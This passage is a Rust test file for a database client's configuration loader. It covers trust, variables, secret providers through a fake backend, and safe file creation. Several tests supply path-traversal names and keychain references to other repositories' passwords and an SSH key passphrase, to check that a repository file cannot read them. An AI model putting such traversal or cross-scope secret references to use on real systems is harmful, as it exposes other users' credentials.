//! Configuration tests with temporary directories and a fake secret backend
//! (the real keychain and environment are never touched, but for the two `#[ignore]`d
//! `system_keychain_…` tests, which CI's Windows job runs by name).

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::Mutex;

use spelaion_config::{
    ConnectionDraft, ConnectionFile, ConnectionId, Engine, HopDraft, KubernetesDraft, LocalPort,
    Password, PasswordChoice, ProxyDraft, ProxyType, ResolveError, Resolver, SecretBackend, Source,
    SshAuth, SystemBackend, TlsModeConfig, TrustStore, TunnelDraft, TunnelDraftOptions, TunnelFile,
    TunnelPasswords, TunnelSettings, WritePolicy, add_connection, add_tunnel, connection_account,
    connection_password_stored, create_connection, delete_connection, delete_tunnel, load,
    named_account, proxy_account, set_value, slug, tunnel_account, tunnel_passwords_stored,
    update_tunnel,
};
use spelaion_driver_api::{Secret, TlsMode};

/// Temporary directory with a repository and a user directory; deleted at the end.
struct Fixture {
    base: PathBuf,
}

impl Fixture {
    fn new(name: &str) -> Self {
        let base =
            std::env::temp_dir().join(format!("spelaion-config-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(base.join("repo/.spelaion")).unwrap();
        std::fs::create_dir_all(base.join("user")).unwrap();
        Self { base }
    }

    fn repo(&self) -> PathBuf {
        self.base.join("repo")
    }

    fn user(&self) -> PathBuf {
        self.base.join("user")
    }

    fn write(&self, relative: &str, content: &str) -> PathBuf {
        let path = self.base.join(relative);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, content).unwrap();
        path
    }

    /// Trusts the repository as it is now (ADR-022 pins its content).
    fn trusted(&self) -> TrustStore {
        let mut trust = TrustStore::load(&self.user()).unwrap();
        trust
            .trust(&load(Some(&self.repo()), &self.user()))
            .unwrap();
        trust
    }
}

impl Drop for Fixture {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.base);
    }
}

#[derive(Default)]
struct FakeBackend {
    keychain: Mutex<BTreeMap<String, String>>,
    env: BTreeMap<String, String>,
    runs: Mutex<Vec<String>>,
    fail_keychain: bool,
    /// There is no keychain at all (Linux without a Secret Service).
    no_keychain: bool,
    /// The keychain is there, but reading fails (locked, refused).
    locked_read: bool,
    /// Simulates a helper failing with private command output.
    run_error: Option<spelaion_config::CommandError>,
    /// Writes answer `Ok` and keep nothing, as a Secret Service that accepts an item and
    /// loses it.
    drops_writes: bool,
}

impl SecretBackend for FakeBackend {
    fn keychain_get(&self, account: &str) -> Result<Option<String>, String> {
        if self.no_keychain {
            return Err(spelaion_config::KEYCHAIN_UNAVAILABLE.into());
        }
        if self.locked_read {
            return Err("keychain locked".into());
        }
        Ok(self.keychain.lock().unwrap().get(account).cloned())
    }

    fn keychain_available(&self) -> bool {
        !self.no_keychain
    }

    fn keychain_set(&self, account: &str, secret: &str) -> Result<(), String> {
        if self.no_keychain {
            return Err(spelaion_config::KEYCHAIN_UNAVAILABLE.into());
        }
        if self.fail_keychain {
            return Err("keychain locked".into());
        }
        if self.drops_writes {
            return Ok(());
        }
        self.keychain
            .lock()
            .unwrap()
            .insert(account.into(), secret.into());
        Ok(())
    }

    fn keychain_delete(&self, account: &str) -> Result<(), String> {
        if self.no_keychain {
            return Err(spelaion_config::KEYCHAIN_UNAVAILABLE.into());
        }
        if self.fail_keychain {
            return Err("keychain locked".into());
        }
        self.keychain.lock().unwrap().remove(account);
        Ok(())
    }

    fn env(&self, name: &str) -> Option<String> {
        self.env.get(name).cloned()
    }

    fn run(&self, program: &str, args: &[&str]) -> Result<String, spelaion_config::CommandError> {
        self.runs
            .lock()
            .unwrap()
            .push(format!("{program} {}", args.join(" ")));
        Ok(format!("output-of-{program}"))
    }

    fn run_shell(&self, command: &str) -> Result<String, spelaion_config::CommandError> {
        self.runs.lock().unwrap().push(format!("shell {command}"));
        if let Some(error) = &self.run_error {
            return Err(error.clone());
        }
        Ok("output-of-shell".into())
    }
}

/// Keychain entry of a repository connection of the fixture.
fn repo_account(fx: &Fixture, path: &str) -> String {
    connection_account(&load(Some(&fx.repo()), &fx.user()), &ws(path))
}

/// Keychain entry of a hop (from 0) of a repository tunnel of the fixture.
fn repo_hop(fx: &Fixture, tunnel: &str, hop: usize) -> String {
    tunnel_account(
        &load(Some(&fx.repo()), &fx.user()),
        Source::Workspace,
        tunnel,
        hop,
    )
}

fn ws(path: &str) -> ConnectionId {
    ConnectionId {
        source: Source::Workspace,
        path: path.into(),
    }
}

const ORDERS: &str = r#"
schema_version = 1
name = "Orders (prod)"
engine = "postgres"
env = "prod"
host = "orders-${env:REGION}.internal"
database = "orders"
user = "${user.db_user}"
password = { secret = "keychain" }
tunnel = "bastion"

[tls]
mode = "verify-full"
ca = "certs/ca.pem"

[mcp]
exposed = true
max_rows = 500
writes = "allow"
"#;

const BASTION: &str = r#"
schema_version = 1

[[hops]]
host = "jump.example.com"
user = "${user.db_user}"

[[hops]]
host = "10.0.0.5"
port = 2222
user = "deploy"
auth = ["key", "password"]
identity_file = "~/.ssh/id_ed25519"
password = { secret = "prompt" }
"#;

#[test]
fn loads_both_layers_with_folders_and_ids() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("layers");
    fx.write("repo/.spelaion/connections/prod/orders.toml", ORDERS);
    fx.write(
        "repo/.spelaion/connections/local.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"data/app.db\"\n",
    );
    fx.write("repo/.spelaion/tunnels/bastion.toml", BASTION);
    fx.write(
        "user/connections/scratch.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \":memory:\"\n",
    );
    fx.write("user/user.toml", "[vars]\ndb_user = \"ana\"\n");
    std::fs::create_dir_all(fx.repo().join("src/deep")).unwrap();

    // The repository is found from a subdirectory, like git.
    let config = load(Some(&fx.repo().join("src/deep")), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    assert_eq!(config.workspace_root.as_deref(), Some(fx.repo().as_path()));

    let ids: Vec<String> = config
        .connections
        .iter()
        .map(|c| c.id.to_string())
        .collect();
    assert_eq!(ids, ["local", "prod/orders", "~/scratch"]);
    let orders = config.connection(&ws("prod/orders")).unwrap();
    assert_eq!(orders.name(), "Orders (prod)");
    assert_eq!(orders.folders(), ["prod"]);
    assert_eq!(orders.file.mcp.writes, WritePolicy::Allow);
    assert_eq!(config.user.vars["db_user"], "ana");
    assert_eq!(config.tunnels.len(), 1);
}

#[test]
fn broken_files_are_reported_with_position_and_do_not_hide_others() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("broken");
    fx.write(
        "repo/.spelaion/connections/ok.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"a.db\"\n",
    );
    fx.write(
        "repo/.spelaion/connections/typo.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabse = \"a.db\"\n",
    );
    fx.write(
        "repo/.spelaion/connections/syntax.toml",
        "schema_version = 1\nengine = \n",
    );
    fx.write(
        "repo/.spelaion/connections/future.toml",
        "schema_version = 9\nengine = \"sqlite\"\ndatabase = \"a.db\"\n",
    );
    fx.write(
        "repo/.spelaion/connections/incomplete.toml",
        "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\n",
    );
    fx.write(
        "repo/.spelaion/connections/engine.toml",
        "schema_version = 1\nengine = \"snowflake\"\n",
    );

    let config = load(Some(&fx.repo()), &fx.user());
    assert_eq!(config.connections.len(), 1);
    let problem = |file: &str| {
        config
            .problems
            .iter()
            .find(|p| p.file.ends_with(file))
            .unwrap_or_else(|| panic!("no problem for {file}: {:?}", config.problems))
    };
    let typo = problem("typo.toml");
    assert_eq!((typo.line, typo.column), (Some(3), Some(1)), "{typo}");
    assert!(typo.message.contains("databse"), "{typo}");
    assert_eq!(problem("syntax.toml").line, Some(2));
    assert!(problem("future.toml").message.contains("newer version"));
    assert!(
        problem("incomplete.toml")
            .message
            .contains("database, user")
    );
    assert!(problem("engine.toml").message.contains("snowflake"));
}

#[test]
fn workspace_connections_need_trust_but_personal_ones_do_not() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("trust");
    fx.write(
        "repo/.spelaion/connections/db.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"a.db\"\n",
    );
    fx.write(
        "user/connections/mine.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"b.db\"\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();

    let untrusted = TrustStore::load(&fx.user()).unwrap();
    let resolver = Resolver::new(&config, &untrusted, &backend);
    assert!(matches!(
        resolver.resolve(&ws("db")),
        Err(ResolveError::Untrusted { .. })
    ));
    let mine = resolver
        .resolve(&ConnectionId {
            source: Source::User,
            path: "mine".into(),
        })
        .unwrap();
    assert_eq!(Path::new(&mine.params.database), fx.user().join("b.db"));

    // Trust is stored and survives a reload.
    fx.trusted();
    let reloaded = TrustStore::load(&fx.user()).unwrap();
    assert!(reloaded.is_trusted(&fx.repo()));
    let resolved = Resolver::new(&config, &reloaded, &backend)
        .resolve(&ws("db"))
        .unwrap();
    assert_eq!(Path::new(&resolved.params.database), fx.repo().join("a.db"));
}

#[test]
fn resolves_variables_paths_tls_and_tunnels() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("resolve");
    fx.write("repo/.spelaion/connections/prod/orders.toml", ORDERS);
    fx.write("repo/.spelaion/tunnels/bastion.toml", BASTION);
    fx.write("user/user.toml", "[vars]\ndb_user = \"ana\"\n");
    let config = load(Some(&fx.repo()), &fx.user());
    let trust = fx.trusted();
    let backend = FakeBackend {
        env: BTreeMap::from([("REGION".into(), "eu".into())]),
        ..Default::default()
    };
    let r = Resolver::new(&config, &trust, &backend)
        .resolve(&ws("prod/orders"))
        .unwrap();

    assert_eq!(r.engine, Engine::Postgres);
    assert!(r.is_production());
    assert_eq!(r.params.host, "orders-eu.internal");
    assert_eq!(r.params.port, 5432);
    assert_eq!(r.params.user, "ana");
    assert_eq!(r.params.tls, TlsMode::VerifyFull);
    assert_eq!(
        r.params.ca_certificate.as_deref(),
        Some(fx.repo().join("certs/ca.pem").as_path())
    );

    let tunnel = r.tunnel.expect("tunnel");
    assert_eq!(tunnel.hops.len(), 2);
    assert_eq!(
        (
            tunnel.hops[0].host.as_str(),
            tunnel.hops[0].port,
            tunnel.hops[0].user.as_str()
        ),
        ("jump.example.com", 22, "ana")
    );
    assert_eq!(tunnel.hops[0].auth, [SshAuth::Agent]);
    assert_eq!(tunnel.hops[1].port, 2222);
    assert_eq!(tunnel.hops[1].auth, [SshAuth::Key, SshAuth::Password]);
    assert!(
        tunnel.hops[1]
            .identity_file
            .as_ref()
            .unwrap()
            .ends_with(".ssh/id_ed25519")
    );
    assert_eq!(tunnel.hops[1].password, Password::Prompt { save_to: None });
}

#[test]
fn missing_variables_say_what_to_add() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("missing-var");
    fx.write("repo/.spelaion/connections/prod/orders.toml", ORDERS);
    fx.write("repo/.spelaion/tunnels/bastion.toml", BASTION);
    let config = load(Some(&fx.repo()), &fx.user());
    let trust = fx.trusted();
    let backend = FakeBackend {
        env: BTreeMap::from([("REGION".into(), "eu".into())]),
        ..Default::default()
    };
    match Resolver::new(&config, &trust, &backend).resolve(&ws("prod/orders")) {
        Err(e @ ResolveError::MissingVariables { .. }) => {
            let message = e.to_string();
            assert!(
                message.contains("${user.db_user}") && message.contains("[vars]"),
                "{message}"
            );
        }
        other => panic!("expected a variable error: {other:?}"),
    }
}

fn with_password(fx: &Fixture, secret: &str) -> spelaion_config::Config {
    fx.write(
        "repo/.spelaion/connections/db.toml",
        &format!("schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\npassword = {{ secret = \"{secret}\" }}\n"),
    );
    load(Some(&fx.repo()), &fx.user())
}

#[test]
fn secrets_resolve_from_each_source() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("secrets");
    let backend = FakeBackend {
        env: BTreeMap::from([("PGPASS".into(), "from-env".into())]),
        ..Default::default()
    };
    // Each secret is a new version of the file: trusted as written.
    let password = |secret: &str| {
        let config = with_password(&fx, secret);
        let trust = fx.trusted();
        Resolver::new(&config, &trust, &backend)
            .resolve(&ws("db"))
            .map(|r| r.password)
    };

    assert_eq!(
        password("env:PGPASS").unwrap(),
        Password::Value(Secret::new("from-env"))
    );
    assert_eq!(
        password("op://Infra/db/password").unwrap(),
        Password::Value(Secret::new("output-of-op"))
    );
    assert_eq!(
        password("cmd:pass show db").unwrap(),
        Password::Value(Secret::new("output-of-shell"))
    );
    assert_eq!(
        password("prompt").unwrap(),
        Password::Prompt { save_to: None }
    );
    assert!(matches!(
        password("env:MISSING"),
        Err(ResolveError::SecretProvider {
            provider: spelaion_config::SecretProviderKind::Environment
        })
    ));
    let failing_helper = FakeBackend {
        run_error: Some(spelaion_config::CommandError::Failed(
            "stderr PRIVATE_DIAGNOSTIC cmd:private-command".into(),
        )),
        ..FakeBackend::default()
    };
    let error = Resolver::new(
        &with_password(&fx, "cmd:private-command"),
        &fx.trusted(),
        &failing_helper,
    )
    .resolve(&ws("db"))
    .unwrap_err();
    assert!(matches!(
        &error,
        ResolveError::SecretProvider {
            provider: spelaion_config::SecretProviderKind::Command
        }
    ));
    let public = error.to_string();
    assert!(public.contains("command"), "{public}");
    assert!(!public.contains("private-command"), "{public}");
    assert!(!public.contains("PRIVATE_DIAGNOSTIC"), "{public}");
    // A command that ran out of time says so, still without its reference.
    let hanging_helper = FakeBackend {
        run_error: Some(spelaion_config::CommandError::TimedOut {
            limit: spelaion_config::SECRET_COMMAND_LIMIT,
            stopped: true,
        }),
        ..FakeBackend::default()
    };
    let error = Resolver::new(
        &with_password(&fx, "cmd:private-command"),
        &fx.trusted(),
        &hanging_helper,
    )
    .resolve(&ws("db"))
    .unwrap_err();
    assert!(matches!(
        &error,
        ResolveError::SecretProviderTimedOut {
            provider: spelaion_config::SecretProviderKind::Command,
            limit,
            stopped: true,
        } if *limit == spelaion_config::SECRET_COMMAND_LIMIT
    ));
    assert_eq!(
        error.to_string(),
        "the configured command secret provider did not finish within 30 seconds and was stopped"
    );
    assert!(matches!(
        password("vault://x"),
        Err(ResolveError::Config(_))
    ));

    let runs = backend.runs.lock().unwrap().clone();
    assert_eq!(runs[0], "op read op://Infra/db/password");
    assert_eq!(runs[1], "shell pass show db");
}

#[test]
fn keychain_asks_the_first_time_and_remembers() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("keychain");
    let backend = FakeBackend::default();
    let config = with_password(&fx, "keychain");
    let trust = fx.trusted();
    let resolver = Resolver::new(&config, &trust, &backend);

    let first = resolver.resolve(&ws("db")).unwrap();
    let Password::Prompt {
        save_to: Some(account),
    } = &first.password
    else {
        panic!("the first time it must ask: {:?}", first.password)
    };
    assert_eq!(account, &repo_account(&fx, "db"));
    // Without remembering, the typed password is only used for this connection.
    assert_eq!(
        first.connect_params(Some(Secret::new("typed"))).password,
        Some(Secret::new("typed"))
    );

    resolver
        .remember_password(account, &Secret::new("stored"))
        .unwrap();
    let second = resolver.resolve(&ws("db")).unwrap();
    assert_eq!(second.password, Password::Value(Secret::new("stored")));
    assert_eq!(
        second.connect_params(None).password,
        Some(Secret::new("stored"))
    );
}

/// Names the app gives other entries, each with a value a repository's file must never read
/// (ADR-111): another repository's connection, a personal connection, a key's remembered
/// passphrase and SpelaionSSH's own entries.
const OTHER_ENTRIES: [&str; 5] = [
    "repo:/work/another-repo/orders/password",
    "~/orders/password",
    "key:/home/ana/.ssh/id_ed25519",
    "ssh~/bastion/password",
    "ssh-repo:/work/another-repo/bastion/password",
];

fn keychain_with_other_entries() -> FakeBackend {
    let backend = FakeBackend::default();
    let mut keychain = backend.keychain.lock().unwrap();
    for (i, entry) in OTHER_ENTRIES.iter().enumerate() {
        keychain.insert((*entry).into(), format!("other-secret-{i}"));
    }
    keychain.insert("shared-db".into(), "personal-shared".into());
    drop(keychain);
    backend
}

#[test]
fn a_repository_named_keychain_entry_is_its_own() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("named-own");
    let backend = keychain_with_other_entries();
    let config = with_password(&fx, "keychain:shared-db");
    let trust = fx.trusted();
    let resolver = Resolver::new(&config, &trust, &backend);

    // Under the repository's canonical path, as its own entries are.
    let scoped = named_account(&config, Source::Workspace, "shared-db").unwrap();
    let root = repo_account(&fx, "x");
    let root = root.strip_suffix("x/password").unwrap();
    assert_eq!(scoped, format!("{root}shared-db"));
    assert!(scoped.starts_with("repo:"), "{scoped}");

    // The raw name a personal file reads is not read: asked, and remembered under the
    // repository's name.
    let first = resolver.resolve(&ws("db")).unwrap();
    assert_eq!(
        first.password,
        Password::Prompt {
            save_to: Some(scoped.clone())
        }
    );
    resolver
        .remember_password(&scoped, &Secret::new("team-value"))
        .unwrap();
    let second = resolver.resolve(&ws("db")).unwrap();
    assert_eq!(second.password, Password::Value(Secret::new("team-value")));
    assert_eq!(
        backend.keychain.lock().unwrap()["shared-db"],
        "personal-shared",
        "the personal entry of that name is left as it was"
    );

    // A name that climbs out of the repository's path is still under it: an entry's name is
    // text, never a path.
    let climbing = named_account(
        &config,
        Source::Workspace,
        "../another-repo/orders/password",
    )
    .unwrap();
    assert!(climbing.starts_with(root), "{climbing}");
    assert!(!OTHER_ENTRIES.contains(&climbing.as_str()));
}

#[test]
fn a_repository_cannot_name_another_repository_a_personal_or_a_key_entry() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("named-other");
    let backend = keychain_with_other_entries();
    for entry in OTHER_ENTRIES {
        let config = with_password(&fx, &format!("keychain:{entry}"));
        // Each reference is a new version of the file: trusted as written.
        let trust = fx.trusted();
        let error = Resolver::new(&config, &trust, &backend)
            .resolve(&ws("db"))
            .unwrap_err();
        assert!(
            matches!(error, ResolveError::Config(_)),
            "{entry}: {error:?}"
        );
        let message = error.to_string();
        assert!(message.contains("write \"keychain\""), "{entry}: {message}");
        assert!(!message.contains("other-secret"), "{entry}: {message}");
        assert!(
            named_account(&config, Source::Workspace, entry).is_err(),
            "{entry}"
        );
        // `spelaiondb check` says so before anyone connects.
        let findings = spelaion_config::check_workspace(&fx.repo());
        assert!(
            findings
                .iter()
                .any(|f| f.severity == spelaion_config::Severity::Error
                    && f.message.contains(&format!("keychain:{entry}"))),
            "{entry}: {findings:?}"
        );
    }

    // Nor through a repository network profile's hop.
    fx.write(
        "repo/.spelaion/connections/db.toml",
        "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\ntunnel = \"hop\"\n",
    );
    for entry in OTHER_ENTRIES {
        fx.write(
            "repo/.spelaion/tunnels/hop.toml",
            &format!(
                "schema_version = 1\n\n[[hops]]\nhost = \"jump\"\nuser = \"ops\"\nauth = [\"password\"]\npassword = {{ secret = \"keychain:{entry}\" }}\n"
            ),
        );
        let config = load(Some(&fx.repo()), &fx.user());
        let trust = fx.trusted();
        let error = Resolver::new(&config, &trust, &backend)
            .resolve(&ws("db"))
            .unwrap_err();
        assert!(
            matches!(error, ResolveError::Config(_)),
            "{entry}: {error:?}"
        );
    }
    // A name of its own is under the repository's path there too.
    fx.write(
        "repo/.spelaion/tunnels/hop.toml",
        "schema_version = 1\n\n[[hops]]\nhost = \"jump\"\nuser = \"ops\"\nauth = [\"password\"]\npassword = { secret = \"keychain:shared-db\" }\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let trust = fx.trusted();
    let resolved = Resolver::new(&config, &trust, &backend)
        .resolve(&ws("db"))
        .unwrap();
    assert_eq!(
        resolved.tunnel.unwrap().hops[0].password,
        Password::Prompt {
            save_to: Some(named_account(&config, Source::Workspace, "shared-db").unwrap())
        }
    );
}

#[test]
fn a_personal_named_keychain_entry_is_the_name_itself() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("named-personal");
    let backend = keychain_with_other_entries();
    let mine = ConnectionId {
        source: Source::User,
        path: "mine".into(),
    };
    let write = |secret: &str| {
        fx.write(
            "user/connections/mine.toml",
            &format!("schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\npassword = {{ secret = \"{secret}\" }}\n"),
        );
        load(Some(&fx.repo()), &fx.user())
    };
    let config = write("keychain:shared-db");
    let trust = fx.trusted();
    let resolved = Resolver::new(&config, &trust, &backend)
        .resolve(&mine)
        .unwrap();
    // Shared on purpose, as SpelaionSSH's personal files read it.
    assert_eq!(
        resolved.password,
        Password::Value(Secret::new("personal-shared"))
    );
    // The app's own names are refused in the personal layer too.
    for entry in OTHER_ENTRIES {
        let config = write(&format!("keychain:{entry}"));
        let error = Resolver::new(&config, &trust, &backend)
            .resolve(&mine)
            .unwrap_err();
        assert!(
            matches!(error, ResolveError::Config(_)),
            "{entry}: {error:?}"
        );
    }
}

#[test]
fn edits_keep_comments_and_layout() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("edit");
    let original = "# Orders database: do not touch on Fridays\nschema_version = 1\nengine = \"postgres\" # engine\nhost = \"old-host\" # change after the migration\ndatabase = \"orders\"\nuser = \"app\"\n";
    let file = fx.write("repo/.spelaion/connections/orders.toml", original);

    set_value(&file, &["host"], "new-host").unwrap();
    set_value(&file, &["tls", "mode"], "verify-full").unwrap();
    let edited = std::fs::read_to_string(&file).unwrap();
    assert!(
        edited.starts_with("# Orders database: do not touch on Fridays\n"),
        "{edited}"
    );
    assert!(
        edited.contains("host = \"new-host\" # change after the migration"),
        "{edited}"
    );
    assert!(
        edited.contains("engine = \"postgres\" # engine"),
        "{edited}"
    );
    assert!(edited.contains("[tls]\nmode = \"verify-full\""), "{edited}");

    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    assert_eq!(config.connections[0].file.host.as_deref(), Some("new-host"));

    spelaion_config::remove_value(&file, &["tls", "mode"]).unwrap();
    assert!(
        !std::fs::read_to_string(&file)
            .unwrap()
            .contains("verify-full")
    );
}

#[test]
fn creates_new_connection_files() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("create");
    let dir = fx.repo().join(".spelaion/connections");
    let file = ConnectionFile {
        schema_version: 1,
        name: Some("Analytics".into()),
        description: None,
        tags: Vec::new(),
        engine: Engine::Sqlite,
        env: None,
        host: None,
        port: None,
        database: Some("data/analytics.db".into()),
        engine_kind: None,
        external_engine: None,
        file_folder: false,
        pooler: None,
        cleartext_password: false,
        databases: None,
        all_databases: false,
        user: None,
        password: None,
        tunnel: None,
        local_port: None,
        kubernetes: None,
        sqlite3: None,
        read_only: true,
        keepalive: None,
        connect_timeout: None,
        statement_timeout: None,
        tls: Default::default(),
        session: Default::default(),
        mcp: Default::default(),
        masking: Default::default(),
    };
    let path = create_connection(&dir, Source::Workspace, "team/analytics", &file).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(content.starts_with("#:schema https://"), "{content}");
    assert!(
        !content.contains("[tls]") && !content.contains("[mcp]"),
        "default values are not written:\n{content}"
    );

    let config = load(Some(&fx.repo()), &fx.user());
    assert_eq!(config.connections[0].id.to_string(), "team/analytics");
    assert_eq!(config.connections[0].file, file);

    assert!(
        create_connection(&dir, Source::Workspace, "team/analytics", &file).is_err(),
        "must not overwrite"
    );
    assert!(
        create_connection(&dir, Source::Workspace, "../outside", &file).is_err(),
        "must not escape the directory"
    );
}

#[test]
fn json_schemas_are_up_to_date() {
    let _turn = crate::serial::file_turn(module_path!());
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../schema");
    let update = std::env::var("SPELAION_UPDATE_SCHEMA").is_ok();
    for (name, schema) in spelaion_config::json_schemas() {
        let path = dir.join(format!("{name}.schema.json"));
        let expected = serde_json::to_string_pretty(&schema).unwrap() + "\n";
        if update {
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(&path, &expected).unwrap();
        } else {
            let actual = std::fs::read_to_string(&path)
                .unwrap_or_default()
                .replace("\r\n", "\n");
            assert_eq!(
                actual,
                expected,
                "{} is out of date: run SPELAION_UPDATE_SCHEMA=1 cargo test -p spelaion-config",
                path.display()
            );
        }
    }
}

/// An entry a test writes to the system's real keychain. It is this run's alone: taking it fails,
/// before anything is written, if the keychain already holds that name. It is deleted when it is
/// dropped, so a failed assertion leaves nothing behind either.
struct SystemEntry {
    account: String,
}

impl SystemEntry {
    fn take(account: String) -> Self {
        match SystemBackend.keychain_get(&account) {
            Ok(None) => Self { account },
            // Its value is somebody's password: never printed.
            Ok(Some(_)) => panic!("the keychain already has {account}, which is not this test's"),
            Err(error) => panic!("reading the system keychain: {error}"),
        }
    }

    fn read(&self) -> Option<String> {
        SystemBackend
            .keychain_get(&self.account)
            .expect("reading the entry")
    }
}

impl Drop for SystemEntry {
    fn drop(&mut self) {
        // Never a panic here: the test may already be failing.
        if let Err(error) = SystemBackend.keychain_delete(&self.account) {
            eprintln!("{} is still in the keychain: {error}", self.account);
        }
    }
}

/// A name no other run has, for an entry in the real keychain.
fn selftest_name() -> String {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap();
    format!("selftest-{}-{}", std::process::id(), now.as_nanos())
}

/// The real keychain of this machine (Credential Manager, Keychain or Secret Service).
/// `#[ignore]`d because it writes to the user's keychain and a Linux machine may have none: CI's
/// Windows job runs it by name in a step of its own (`ci.yml`, SDB-715), and so can you:
/// `cargo test -p spelaion-config --test config -- --ignored system_keychain`.
#[test]
#[ignore = "writes to the system's real keychain: CI's Windows job runs it by name"]
fn system_keychain_round_trip() {
    let _turn = crate::serial::file_turn(module_path!());
    let entry = SystemEntry::take(selftest_name());
    SystemBackend
        .keychain_set(&entry.account, "test-value")
        .expect("storing in the keychain");
    assert_eq!(entry.read().as_deref(), Some("test-value"));
    SystemBackend
        .keychain_delete(&entry.account)
        .expect("deleting the entry");
    assert_eq!(entry.read(), None);

    // One saved when the app was called SpelunkDB is read, and does not come back once deleted.
    let old = keyring_core::Entry::new("SpelunkDB", &entry.account).unwrap();
    old.set_password("test-old-value").expect("storing it");
    assert_eq!(entry.read().as_deref(), Some("test-old-value"));
    SystemBackend
        .keychain_delete(&entry.account)
        .expect("deleting the entry and its old copy");
    assert_eq!(entry.read(), None);
    assert!(matches!(
        old.get_password(),
        Err(keyring_core::Error::NoEntry)
    ));
}

/// Regression: on Windows, Rust escapes quotes as `\"` and `cmd.exe` does not understand it.
/// A command with quotes (paths with spaces) must reach the shell intact.
#[test]
fn shell_commands_keep_their_quotes() {
    let _turn = crate::serial::file_turn(module_path!());
    let out = SystemBackend
        .run_shell(r#"echo "a b""#)
        .expect("running echo");
    if cfg!(windows) {
        assert_eq!(out, r#""a b""#); // cmd's echo keeps the quotes
    } else {
        assert_eq!(out, "a b");
    }
}

fn postgres_draft() -> ConnectionDraft {
    ConnectionDraft {
        source: Source::Workspace,
        folder: "Prod/EU".into(),
        name: "Orders (prod)".into(),
        description: String::new(),
        tags: Vec::new(),
        engine: Engine::Postgres,
        env: "prod".into(),
        host: " db.internal ".into(),
        port: Some(5432),
        database: "orders".into(),
        engine_kind: None,
        external_engine: None,
        file_folder: false,
        pooler: None,
        cleartext_password: false,
        databases: Vec::new(),
        all_databases: false,
        user: "app".into(),
        password: PasswordChoice::Keychain,
        tls_mode: TlsModeConfig::VerifyFull,
        tls_ca: String::new(),
        tls_cert: String::new(),
        tls_key: String::new(),
        tunnel: String::new(),
        local_port: None,
        kubernetes: None,
        sqlite3: String::new(),
        read_only: false,
        keepalive: None,
        connect_timeout: None,
        statement_timeout: None,
        mcp_exposed: true,
        mcp_writes: WritePolicy::Deny,
        mcp_functions: Vec::new(),
        session: Default::default(),
        masking: Default::default(),
    }
}

#[test]
fn slugs_make_safe_file_names() {
    let _turn = crate::serial::file_turn(module_path!());
    assert_eq!(slug("Orders (prod)"), "orders-prod");
    assert_eq!(slug("  Análisis  2026 "), "analisis-2026");
    assert_eq!(slug("Año Ñandú"), "ano-nandu");
    assert_eq!(slug("日本"), "");
    assert_eq!(slug("a__b--c"), "a__b-c");
    assert_eq!(slug("../.."), "");
}

#[test]
fn new_connections_are_written_without_secrets_and_load_back() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-postgres");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    let draft = postgres_draft();
    let id = add_connection(
        &config,
        &draft,
        Some(&Secret::new("s3cr3t-value")),
        &backend,
    )
    .unwrap();
    assert_eq!(id, ws("prod/eu/orders-prod"));

    let path = fx
        .repo()
        .join(".spelaion/connections/prod/eu/orders-prod.toml");
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(!content.contains("s3cr3t-value"), "{content}");
    assert!(content.contains("secret = \"keychain\""), "{content}");
    // The default port is implied, so the file only says what differs.
    assert!(!content.contains("port"), "{content}");
    assert!(content.contains("host = \"db.internal\""), "{content}");
    assert_eq!(
        backend
            .keychain
            .lock()
            .unwrap()
            .get(&repo_account(&fx, "prod/eu/orders-prod"))
            .map(String::as_str),
        Some("s3cr3t-value")
    );

    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let entry = config.connection(&id).unwrap();
    assert_eq!(entry.name(), "Orders (prod)");
    assert_eq!(entry.file.tls.mode, TlsModeConfig::VerifyFull);
    assert!(entry.file.mcp.exposed);
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve(&id)
        .unwrap();
    assert_eq!(
        resolved.password,
        Password::Value(Secret::new("s3cr3t-value"))
    );
    assert_eq!(resolved.params.port, 5432);
}

#[test]
